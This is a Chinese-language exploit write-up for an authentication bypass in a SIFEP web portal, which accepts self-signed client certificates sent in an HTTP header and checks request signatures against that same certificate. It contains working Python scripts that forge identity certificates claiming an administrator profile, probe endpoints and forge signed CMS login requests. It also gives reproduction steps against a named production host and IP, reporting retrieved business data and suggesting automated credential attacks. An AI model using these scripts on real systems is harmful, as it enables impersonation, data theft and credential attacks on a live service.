# SIFEP /sifep-portal/ws/* 客户端证书信任根缺失（自签证书 + 伪造身份 OID + 可伪造请求签名）

> 组件：SIFEP 门户/后台后端（Java/Spring），入口 `/sifep-portal/ws/*`（同族后台 `/sifep/ws/*`）
> 身份载体：HTTP 头 `certificate: <单行 base64-DER>`（不是 mTLS，证书不走 TLS 层）
> 身份来源：X.509 私有扩展 `1.3.6.9.9.0.5.*`
> 结论：服务端不校验证书签发链 / CA / 签名 / 有效期归属，也不校验 userId 存在性 →
> 任意自签证书即被视为有效客户端证书，响应切换为对该证书公钥加密的 CMS；
> 带证书的 POST 强制 CMS 请求签名信封，但验签依据同样是请求头自带证书，可用攻击者私钥伪造。

## 0. 前置条件

- 目标 443 可达（形如 `<env>.cedesrj.mobilidade.<org>`；生产同族 `www.concessoes.<org>` → 200.201.160.61）。
- 零账号 / 零 Cookie / 零 authCode（业务层是否放行另算，见第 8 节）。
- python3 + `cryptography`（或 openssl 3.x）。
- **必须原生 socket+TLS 或 `curl --resolve` 直连源站**；走 mitmproxy / 代理池会干扰握手并造出假响应。
- 实测站点 TLS：TLS1.2 / AES256-GCM-SHA384。

## 1. 生成自签证书并植入身份扩展

身份字段全部放在自定义 OID 下（服务端只读这些 OID）：

| OID | 类型 | 含义 |
|---|---|---|
| 1.3.6.9.9.0.5.0.1 | INTEGER | userId |
| 1.3.6.9.9.0.5.0.2 | UTF8String | fullname |
| 1.3.6.9.9.0.5.0.3 | INTEGER | profile |
| 1.3.6.9.9.0.5.0.4 | UTF8String | profileName |
| 1.3.6.9.9.0.5.0.5 | INTEGER | permissions |
| 1.3.6.9.9.0.5.10.0 | INTEGER | renewCounter |
| 1.3.6.9.9.0.5.10.1 | INTEGER | difficulty |

```python
#!/usr/bin/env python3
# gen_cert.py —— 生成携带身份 OID 的 RSA2048 自签证书
import base64, datetime
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID, ObjectIdentifier


def der_int(n: int) -> bytes:
    """小整数 DER（本场景 userId/profile/permissions 均为 0..255 量级）"""
    assert 0 <= n < 128
    return b"\x02\x01" + bytes([n])


def der_utf8(s: str) -> bytes:
    b = s.encode("utf-8")
    assert len(b) < 128
    return b"\x0c" + bytes([len(b)]) + b


OID = {
    "userId":       ObjectIdentifier("1.3.6.9.9.0.5.0.1"),
    "fullname":     ObjectIdentifier("1.3.6.9.9.0.5.0.2"),
    "profile":      ObjectIdentifier("1.3.6.9.9.0.5.0.3"),
    "profileName":  ObjectIdentifier("1.3.6.9.9.0.5.0.4"),
    "permissions":  ObjectIdentifier("1.3.6.9.9.0.5.0.5"),
    "renewCounter": ObjectIdentifier("1.3.6.9.9.0.5.10.0"),
    "difficulty":   ObjectIdentifier("1.3.6.9.9.0.5.10.1"),
}

key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "test")])   # CN 不参与身份判定
now = datetime.datetime.now(datetime.timezone.utc)

builder = (
    x509.CertificateBuilder()
    .subject_name(name)
    .issuer_name(name)              # 自签：subject == issuer
    .public_key(key.public_key())
    .serial_number(x509.random_serial_number())
    .not_valid_before(now - datetime.timedelta(days=1))
    .not_valid_after(now + datetime.timedelta(days=365))
    # 注意：不要加 BasicConstraints(ca=True)，无 CA 标志同样被接受
    .add_extension(x509.UnrecognizedExtension(OID["userId"],       der_int(1)),           critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["fullname"],     der_utf8("TEST USER")), critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["profile"],      der_int(1)),           critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["profileName"],  der_utf8("Administrador")), critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["permissions"],  der_int(1)),           critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["renewCounter"], der_int(0)),           critical=False)
    .add_extension(x509.UnrecognizedExtension(OID["difficulty"],   der_int(0)),           critical=False)
)
cert = builder.sign(key, hashes.SHA256())

open("our.key", "wb").write(key.private_bytes(
    serialization.Encoding.PEM,
    serialization.PrivateFormat.TraditionalOpenSSL,
    serialization.NoEncryption()))
open("our.pem", "wb").write(cert.public_bytes(serialization.Encoding.PEM))

der = cert.public_bytes(serialization.Encoding.DER)
b64 = base64.b64encode(der).decode()          # 单行，无换行、无 PEM 头
open("our.b64", "w").write(b64)
print("DER=%d bytes, b64=%d chars" % (len(der), len(b64)))
```

> 实测样例：DER 866 字节 / base64 1156 字符；subject == issuer、无 CA 标志。

## 2. 提交证书头

```http
GET /sifep-portal/ws/auth/ HTTP/1.1
Host: <SIFEP_HOST>
certificate: <our.b64>
Connection: close
```

最小探针（原生 socket+TLS，避免代理干扰）：

```python
#!/usr/bin/env python3
# probe_ep.py <IP> <SIFEP_HOST> [path]
import json, socket, ssl, sys

ip, host = sys.argv[1], sys.argv[2]
path = sys.argv[3] if len(sys.argv) > 3 else "/sifep-portal/ws/auth/"
b64 = open("our.b64").read().strip()

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
s = ctx.wrap_socket(socket.create_connection((ip, 443), timeout=10),
                    server_hostname=host)
req = (f"GET {path} HTTP/1.1\r\n"
       f"Host: {host}\r\n"
       f"certificate: {b64}\r\n"
       f"Connection: close\r\n\r\n")
s.sendall(req.encode())

buf = b""
while True:
    chunk = s.recv(65536)
    if not chunk:
        break
    buf += chunk

head, _, body = buf.partition(b"\r\n\r\n")
print(head.decode(errors="replace"))
print("body len =", len(body))
data = json.loads(body)
print("encrypted =", data.get("encrypted"))
if data.get("cms"):
    open("auth_cms.pem", "w").write(data["cms"])
    print("cms saved -> auth_cms.pem")
```

对照矩阵（同一入口、同一证书结构；dev 与 prod 表现一致）：

| 提交内容 | 结果 |
|---|---|
| 带 `1.3.6.9.9.0.5.*` 的自签证书 | `HTTP/1.1 401`，`{"encrypted":true,"cms":"-----BEGIN CMS-----…"}`，len≈4994 |
| 同证书但删除全部 `1.3.6.9.9.0.5.*` 扩展 | `403` len≈2109，CMS 内明文 `Este certificado não possui origem da requisição` |
| `certificate: ""` | `403` `Short read of DER length` |
| `certificate: x` | `403` `Input byte[] should at least have 2 bytes for base64 bytes` |
| `certificate: !!!!` | `403` `Illegal base64 character 21` |
| 不带 `certificate` 头 | 明文 `401` `Não autorizado o código de acesso 0` |

> 判据重点：**成功不是 200，而是 401 + `encrypted:true` + cms 字段**。
> 第一条对照证明身份确实来自这些 OID（去掉即被认定"没有请求来源"）。

## 3. 解密回包，证明服务端接受了你的证书

```bash
# CMS 两层：先 verify（-noverify 表示不校验证书链，正好对应目标服务端的缺失），再 decrypt
openssl cms -verify  -noverify -inform PEM -in auth_cms.pem -out inner.pem
openssl cms -decrypt -inform PEM -in inner.pem -inkey our.key -recip our.pem -out plain.txt
cat plain.txt
```

实测回显：

```json
{"owner":"<SHA1(server SPKI)>","data":"<base64 内层 JSON>","target":"<SHA1(our SPKI)>"}
```

- `target` = `SHA1(我方证书 SubjectPublicKeyInfo DER)` → 服务端把加密目标绑定到**攻击者提交的证书**。
- `owner` = `SHA1(服务端 CN=sifep 证书 SubjectPublicKeyInfo DER)` → 服务端自身身份。

交叉校验：

```bash
openssl x509 -in our.pem -pubkey -noout | openssl pkey -pubin -outform DER | openssl sha1
openssl s_client -connect <IP>:443 -servername <SIFEP_HOST> -showcerts </dev/null 2>/dev/null \
  | openssl x509 -pubkey -noout | openssl pkey -pubin -outform DER | openssl sha1
```

内层 `data` 是 base64：

```bash
echo '<data 字段>' | base64 -d
# {"temErro":true,"msg":null,"msgsErro":["Não autorizado o código de acesso 0"],...}
```

## 4. 身份伪造边界

- 把 `userId` 改成 `999999`、`profile` 改 `99`（均不存在）→ 服务端**同样接受**并返回针对你公钥加密的 CMS，无用户存在性校验。
- 证书无需 CA 标志、无需任何真实 CA 签发、有效期随意（未观察到有效期校验）。
- 因此可批量生成任意"身份物料"，并能解密服务端回包（私钥在自己手里）。

## 5. 失败排查

| 现象 | 原因 |
|---|---|
| `403 Illegal base64 character 21` | b64 里混了换行 / PEM 头（base64 必须单行） |
| `403 Input byte[] should at least have 2 bytes for base64 bytes` | 头值太短（如 `x`） |
| `403 Short read of DER length` | 头值为空串 |
| `403 Este certificado não possui origem da requisição` | 证书缺 `1.3.6.9.9.0.5.*` 扩展 |
| 明文 401 `Não autorizado o código de acesso 0` | `certificate` 头没带上，或被前置层剥掉 |
| 解密失败 / recipient 不匹配 | 用了错误私钥，或中间有代理改写了响应 |
| 连接被重置 / 拿到代理页 | 走了 mitmproxy/代理池；改原生 socket+TLS 或 `--resolve` 直连源站 |

## 6. 生产环境复现（www.concessoes.<org> → 200.201.160.61）

原生 socket+TLS 直连（SNI/Host=www.concessoes.<org>）：

1. `GET /sifep-portal/ws/auth/` 无头 → `401` len=130 明文 `{"temErro":true,"msgsErro":["Não autorizado o código de acesso 0"]}`。
2. 同端点带自签 DER b64 → `401` len=4994 `{"encrypted":true,"cms":"-----BEGIN CMS-----…"}`；
   `openssl cms -verify -noverify` 通过，用我方私钥解出
   `{"owner":"68d31f145c588d960cf3b630e1c39e1ff6362723","data":"<b64 401 文案>","target":"421efb9265ce560e13b79310c831b8a7647625ba"}`。
   owner = 生产 CN=sifep 服务端证书 SPKI SHA1；target = 我方自签证书 SPKI SHA1。
3. `GET /sifep-portal/ws/generic/edital` 带同一证书头 → **`200`，约 82380B CMS**，解密后为完整 edital 业务 JSON。
   → 生产环境下该原语已经不止"信任根缺失"，而是直接拿到业务数据。
4. 对照组与 dev 完全一致：`certificate:""`→403 `Short read of DER length`；`x`→403 `at least have 2 bytes`；`!!!!`→403 `Illegal base64 character 21`；无 OID 扩展证书→403 CMS 内 `Este certificado não possui origem da requisição`。
5. `POST /sifep-portal/ws/loginPortal/login` 带证书 + 明文 JSON → `403`，CMS 内 `A requisição não possui o envelope de assinatura CMS`。

## 7. 伪造请求签名信封（403 → 200）

服务端对带证书的 POST 强制 CMS SignedData 信封，但验签用的是请求头里**自带的证书**，因此攻击者私钥即可签出"合法"信封。

```python
#!/usr/bin/env python3
# forge_login.py —— 自签证书 + 伪造 CMS 请求签名信封
# 依赖：our.pem / our.key / our.b64（第 1 节产出）、srv.pem（匿名取服务端证书）
import base64, hashlib, json, subprocess, time

SRV_SPKI_SHA1 = "68d31f145c588d960cf3b630e1c39e1ff6362723"   # owner，来自 srv.pem
OUR_SPKI_SHA1 = "421efb9265ce560e13b79310c831b8a7647625ba"   # target，来自 our.pem

payload = json.dumps({"email": "zz_nouser@example.invalid", "senha": "Xx1!aaaa"},
                     separators=(",", ":"))
inner = json.dumps({"data": payload, "owner": SRV_SPKI_SHA1, "target": OUR_SPKI_SHA1},
                   separators=(",", ":"))
open("inner.json", "w").write(inner)

# 1) EnvelopedData：用服务端公钥加密 inner（服务端私钥才能解）
subprocess.run(["openssl","cms","-encrypt","-aes-128-cbc","-in","inner.json",
                "-outform","PEM","-out","env.pem","-recip","srv.pem"], check=True)
# 2) SignedData：用攻击者私钥签名（服务端只拿请求头证书验签，不校验链）
subprocess.run(["openssl","cms","-sign","-nodetach","-md","sha256",
                "-in","env.pem","-outform","PEM","-out","req.cms",
                "-signer","our.pem","-inkey","our.key"], check=True)

cms = open("req.cms").read()
date = int(time.time() * 1000)
nonce = 1
h = hashlib.sha256(("%s%d%d%s" % (cms, date, nonce, SRV_SPKI_SHA1)).encode()).hexdigest()
body = json.dumps({"cms": cms, "date": date, "signed": True,
                   "encrypted": True, "nonce": nonce, "hash": h}, separators=(",", ":"))
open("body.json", "w").write(body)
print("body bytes =", len(body))
```

```http
POST /sifep-portal/ws/loginPortal/login HTTP/1.1
Host: <SIFEP_HOST>
certificate: <our.b64>
authCode: 4
Content-Type: application/json
Connection: close

{"cms":"-----BEGIN CMS-----\n…","date":<ms>,"signed":true,"encrypted":true,"nonce":1,"hash":"<sha256(cms+date+1+owner)>"}
```

实测结果（生产 200.201.160.61）：

- 对照：带证书 + 明文 JSON → `403`，CMS 内 `A requisição não possui o envelope de assinatura CMS`。
- 带上伪造信封 → **`HTTP/1.1 200 OK` len≈5060**；响应 CMS `openssl cms -verify -noverify` 通过、`openssl cms -decrypt -inkey our.key` 解出
  `{"owner":"<srv SPKI>","data":"<b64>","target":"<our SPKI>"}`，data 解出
  `{"temErro":true,"msg":null,"msgsErro":["Usuario ou senha inválidos"],...,"usuario":null}`
  → 已进入真实登录业务逻辑（账号不存在，所以是"用户名或密码无效"）。
- 第二张自签证书（userId=999999）同样通过：`200` len≈4978。

含义：客户端证书 / 请求签名这一层身份与完整性保护形同虚设；可对 login 等受保护端点做自动化凭据攻击，也可用任意私钥构造被服务端接受的签名请求。

## 8. 定级说明

- 生产环境已证：自签证书被当作有效身份、响应按攻击者公钥加密、`/ws/generic/edital` 匿名 200 拿到完整业务 JSON、`/ws/loginPortal/login` 的请求签名信封可用攻击者私钥伪造并进入业务逻辑。
- 因此本条为 high：既是身份物料伪造原语，也是可直接用于凭据攻击的签名绕过。
- 与本库 `sifep-ws-exact-url-whitelist-anon-admin-profile-userid-enum`（/sifep/ws/* 方法级鉴权漏配）配合时风险叠加：那条提供免证书的匿名读，本条提供加密信道与签名伪造，可覆盖需要 CMS 信封的写/改密类端点。

## 9. 检索关键词

SIFEP、`certificate` 头、`/sifep-portal/ws/auth/`、`/sifep-portal/ws/generic/edital`、`/sifep-portal/ws/loginPortal/login`、自签证书、X.509 私有扩展 `1.3.6.9.9.0.5.0.1`、CMS/PKCS#7 envelope、`target`/`owner` SPKI SHA1、`A requisição não possui o envelope de assinatura CMS`、`Este certificado não possui origem da requisição`。